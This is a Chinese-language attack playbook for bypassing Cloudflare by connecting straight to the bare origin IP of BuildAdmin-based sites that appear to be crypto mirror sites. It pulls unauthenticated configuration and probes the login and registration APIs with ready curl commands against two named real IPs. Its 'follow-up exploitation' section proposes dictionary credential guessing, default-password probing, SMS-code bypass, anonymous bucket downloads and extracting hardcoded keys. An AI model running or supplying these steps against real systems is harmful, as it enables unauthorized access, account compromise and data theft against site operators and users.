# 裸 IP 直连 CF 之后的 BuildAdmin 源站：未鉴权配置泄露 + 完整用户业务 API 暴露

## 适用面
- 目标形态：Vue SPA 壳（前端放在路径目录下，如 `/toobit3/#/page`）+ PHP BuildAdmin（ThinkPHP）后端，前置 Cloudflare，典型多开镜像站。
- 核心事实：CF 前置域因源站变更/证书问题返回 `530 error code: 1016 (Origin DNS error)` 时，源站 IP 往往仍在别处存活；直连裸 IP 即绕开 Cloudflare 的全部 WAF / 限流 / 人机校验。
- BuildAdmin 的 `api/index/appInfo` 默认无需任何鉴权，是零成本判定“这台 IP 是不是运营方后端”的探针。
- 同一默认站点上，`api/index/home`、`api/coin_data/*` 与 `api/user/*`（注册/登录/余额/地址/充值/提现）全部可达；鉴权中间件在源站照常生效（303 need login），但**不再经 CF**。

## 前置条件
1. 一个候选源站 IP（来源：历史 DNS 解析、TLS 证书 CN 反查、APK/WGT 下载域解析、邮件头 Received、OSS 桶域名等）。
2. 出口能直连该 IP 的 80（本机有 HTTP 代理时**必须** `--noproxy '*'`，否则代理按 Host 分流会造出假象）。
3. 无需任何账号、Cookie、Token。
4. Host 头与前缀域名无关：`Host: <IP>`、`Host: <CF_DOMAIN>` 都能命中同一默认站。

## Step 0 — 确认 CF 面确实断了（或仅为对照）
```bash
curl -sS -D - -o /dev/null https://<CF_DOMAIN>/index.php/api/index/appInfo
```
判据：`HTTP/2 530` + 正文 `error code: 1016 (Origin DNS error)`。说明 CF 到源站的解析已断，但源站进程可能还活着 —— 这正是裸 IP 值得一试的信号。

## Step 1 — 裸 IP 默认站点定型（构建指纹）
```bash
curl -sS --noproxy '*' -D - -A "$ARTEX_UA" http://<ORIGIN_IP>/index.html
```
判据（任一组合即可定性）：
- `200`，`Content-Length` 固定（本例 **14114**）
- `ETag: "6ad2ecb8-3722"`、`Last-Modified`
- 正文 `<title>Loading...</title>` + `/assets/index-XXXX.js`
- 与运营方归档/CF 历史快照做 sha256 逐字节比对：本例 `e8d7dffa23c41b100676c174c4992937936d27d7c0ce7367ebe9ead7ff80b75e` 一致。

比对一致 ⇒ 该 IP 跑的是同一套运营方构建，不是别人的默认站。

## Step 2 — 未鉴权 appInfo（核心命中）
```bash
curl -sS --noproxy '*' -D - -A "$ARTEX_UA" \
  -H 'Accept: application/json' \
  http://<ORIGIN_IP>/index.php/api/index/appInfo
```
判据：`200` + `Content-Type: application/json; charset=utf-8` + 约 344B，形如：
```json
{"code":1,"msg":"","time":1794274945,"data":{
  "appVersion":"5.1.1",
  "androidDownloadUrl":"https://<APP_DL_DOMAIN>/<name>.apk",
  "iosDownloadUrl":"https://<IOS_DL_DOMAIN>:8443/api/c/<code>",
  "wgtDownloadUrl":"https://<OSS_DOMAIN>/down/<app>_<ver>.wgt"
}}
```
字段语义：下发 App 版本号 + Android APK / iOS 分发 / WGT 热更新包三个下载地址。
泄露价值：下游分发域、OSS 主机、App 版本（可用于指纹与后续安装包拉取）。

## Step 3 — Host 对照，排除“默认站点巧合”
```bash
curl -sS --noproxy '*' --resolve <CF_DOMAIN>:80:<ORIGIN_IP> \
  -H "Host: <CF_DOMAIN>" http://<CF_DOMAIN>/index.php/api/index/appInfo
```
判据：与 Step2 返回**同一份 JSON**（仅 `time` 不同）⇒ 裸 IP 的默认站点就是运营方源站，不依赖 Host 路由命中。

## Step 4 — 多 IP 交叉 + 归属固化
- 同一套响应在 ≥2 个同网段 IP 复现（本例阿里云 HK 段 `47.239.4.190` / `47.238.203.16`，互为镜像）。
- `wgtDownloadUrl` / `androidDownloadUrl` 指向运营方独有域 ⇒ 归属硬证据。
- 记录 `Server`、`ETag`、sha256，作为后续“同团伙镜像”的识别指纹。

## Step 5 — 同一源站的未鉴权业务配置面
```bash
curl -sS --noproxy '*' http://<ORIGIN_IP>/index.php/api/index/home
curl -sS --noproxy '*' http://<ORIGIN_IP>/index.php/api/coin_data/coinList
```
本例实测：
- `api/index/home` → `200`，**6850B**，`code:1`，含 `coinList`(4)、`noticeList`(5 条公告)、`newsList`、`openFaceRecognition=1`、`openUsdtRecharge=1` 等功能开关。
- `api/coin_data/coinList` → `200`，**12873B**，完整币种配置。

价值：币种/公告/开关无需登录即可全量拉取，可直接给出站内运营配置轮廓（是否开 USDT 充值、是否强制人脸等），也是后续注册/提现路径的判据来源。

## Step 6 — 用户业务 API 面：鉴权仍在，但已脱离 CF
```bash
curl -sS --noproxy '*' http://<ORIGIN_IP>/index.php/api/user/userInfo
# → 200, 83B, {"code":303,"msg":"请先登录！","data":{"type":"need login"}}
```
端点在源站上完整暴露（注册、登录、余额、地址、充值方式、提现申请、银行卡、上传均在 `/index.php/api/user/*`、`/index.php/api/*` 下）。鉴权中间件在直连面同样生效 —— 但**绕过 CF 后没有任何边缘限流/挑战**，凭据校验与注册流程可直接进行。

登录面实测（无图形验证码、无速率限制）：
```bash
curl -sS --noproxy '*' -D - http://<ORIGIN_IP>/index.php/api/user/login \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data 'server=1&mobile=19900000000&password=Test123456'
# → HTTP/1.1 200, {"code":0,"msg":"帐户不存在","data":{"leftLoginCount":null}}
```
判据：响应头 `X-Rate-Limit-*` 全为 0，连续请求无 `429`，`leftLoginCount` 为 `null` ⇒ 不强制图形验证码、不做失败计数锁定。

注册面：同一端点族 `/index.php/api/user/register`，本例唯一硬门槛是短信验证码：
```bash
curl -sS --noproxy '*' http://<ORIGIN_IP>/index.php/api/user/register \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data 'mobile=<11位手机号>&password=<pw>&password2=<pw>&fundPassword=<fund_pw>&fundPassword2=<fund_pw>&invitationCode=<邀请码>&codeType=mobile'
# → {"code":0,"msg":"请输入正确的短信验证码"}
```
即注册/登录链路在源站上全程可打，卡点只剩短信码本身（可另查短信下发接口是否有回显/可绕过）。

## 判据汇总（报出线）
| # | 判据 | 作用 |
|---|------|------|
| 1 | `/index.html` 大小 + ETag + sha256 与运营方构建一致 | 证明是运营方构建 |
| 2 | `appInfo` 200 + `code:1` + 三端下载地址非空 | 证明未鉴权配置泄露 |
| 3 | 改 Host 后响应不变 | 排除巧合/代理假象 |
| 4 | ≥2 IP 复现 | 归属加固 |
| 5 | `home` / `coinList` 200 + 真实币种/公告 | 证明业务配置未鉴权暴露 |
| 6 | `user/*` 回 303 need login（不是 404） | 证明用户业务面存在且可直连 |
| 7 | `user/login` 200 + 无 captcha + `X-Rate-Limit-*` 全 0 + 无 429 | 证明登录面无限速 |
1 + 2 同时成立即可报；3 / 4 用于排除误判；5–7 决定后续可打面。

## 失败时的常见原因
- **走本地代理**：响应来自代理页或另一台主机 → 一律 `--noproxy '*'`，并在 VPS 侧复核（参见方法论 `proxy-host-header-false-origin`）。
- **打的是 CDN 边缘段**：响应头带 `Server: cloudflare` / `cf-ray` → 不是源站，换历史 A 记录。
- **源站只开 443**：80 超时 → 改 `https://` 并 `--resolve` 保留 SNI，必要时 `-k`。
- **appInfo 404**：换成 `/api/index/appInfo`、`/index.php/index/appInfo`；或先探 `/admin/` 确认是 BuildAdmin。
- **默认站点是宝塔默认页/404**：该 IP 不是业务默认站 → 带真实域 Host 头再试。
- **出口被黑洞**：换出口 IP（同任务里已有源站分段封禁的先例）。
- **user/* 全 404 但 appInfo 正常**：路由前缀/版本不同，试 `/api/user/*`、`/index.php/api/*`，或从 `/index.html` 引用的 JS 包里 grep `api/` 找真实前缀。

## 后续利用方向
1. `appInfo` 里的 OSS 域 → 探 public-read 桶，匿名拖 APK / WGT 安装包与 mobileprovision（同任务已有 OSS 条目）。
2. WGT 热更新包 → 静态解包，恢复前端接口清单、baseURL、硬编码密钥。
3. 直连源站后 BuildAdmin 后台路径不再经 CF，无限流/挑战 → 在授权与时间盒内做低频探测（默认口令、未下线老接口）。
4. 登录无验证码无限速 → 可做小字典凭据校验（注意账号锁定字段 `leftLoginCount` 是否为 null；本例为 null）。
5. 注册卡点为短信码 → 优先查短信下发/校验接口（发送频率、code 复用、响应差异），而不是盲猜。
6. 用 ETag/sha256 指纹在其它镜像站上快速比对同套构建。